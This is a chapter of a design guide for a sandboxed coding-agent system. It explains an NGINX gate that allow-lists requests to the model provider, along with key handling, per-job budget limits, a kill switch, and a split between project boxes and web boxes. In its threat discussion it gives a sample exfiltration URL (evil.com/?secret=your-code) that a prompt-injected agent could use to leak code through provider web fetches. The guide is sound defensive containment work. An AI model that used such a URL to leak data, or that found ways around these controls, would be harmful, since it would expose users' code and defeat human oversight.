# 5. The gate

[Contents](README.md) · Before: [The box](04-box.md) · Next: [Tools and packages](06-tools.md)

**A box can reach exactly one thing: the model. The gate is an ordinary NGINX between the two. It
adds the key and refuses everything that is not a plain question to the model.**

## Why "plain question" matters

Closing the internet is not enough. Model providers offer to open web pages **for** the model. A
tricked agent could ask for `evil.com/?secret=your-code`, and the provider would fetch it. The box
never touched the internet, and your code is gone.

So the gate reads each question and lets through only a short list of known parts:

| In the question | |
|---|---|
| Text, own tools, own pictures | Passes |
| Web search, web fetch, "online" models, provider plugins | Refused |
| A picture given as a web address | Refused, because the provider would open it |
| Any part that is not on the list | Refused |
| Any other address, such as "list my keys" | Refused |

A question is unpacked and packed again, so nothing can hide in it. In our test all of these were
refused, and normal answers still arrived word by word.

## Keys

A key never enters the box. The agent sends its question without one.

**One exception:** Claude Code with a subscription may need its login inside the box. Use a
separate login for it that you can cancel, and treat it as leakable. With an API key this is not
needed.

## Money

**An order has one total. Every job takes a fixed piece of it before it starts.**

- You say $5, or it is the usual limit. Boss gets $2, the designer $1, and so on, until the $5 is
  given out. The book does the sums, and there is only one book.
- Each piece is an OpenRouter key with that limit. **OpenRouter refuses when it is used up**, so
  the limit holds even if everything in Axon is wrong.
- A job that needs more stops with a handover and asks. It can get another piece.
- Pieces are never taken back or moved while a job runs. That sounds clever and goes wrong.

It is a very good limit, not an exact one: questions already under way can go a little over.
Other providers have no such keys. There the runtime counts, which is a brake and not a wall.
Subscriptions are limited by time.

**Deleting the key is also the emergency stop.** An agent on a machine we cannot reach cannot
think any more.

## Reading the web

An agent that sees your project cannot read the web. An agent that reads the web cannot see your
project. **There are two kinds of box, and no third:**

| | Project box | Web box |
|---|---|---|
| Your project | Yes | No |
| Web search and pages, through the provider | No | Yes |
| Model | Yes | Yes |

When a coder needs to look something up, it asks for a web helper: *"How does Stripe test mode
work?"* **You see that question and tap yes**, because a tricked agent could hide your code in it.
You can allow it for a whole order: then questions of up to 300 characters pass without you.

The web helper's report comes back marked as text from strangers.

## Limitations

- **The model provider sees what the agent sends it.** That is how models work.
- 300 characters are still 300 characters. Allowing them for an order is a small, known hole.
- The list of known parts must follow the providers. A new useful feature is refused until we add
  it. That is the right way round.
- Each kind of provider needs its own list. OpenRouter's was tried, Anthropic's not yet.
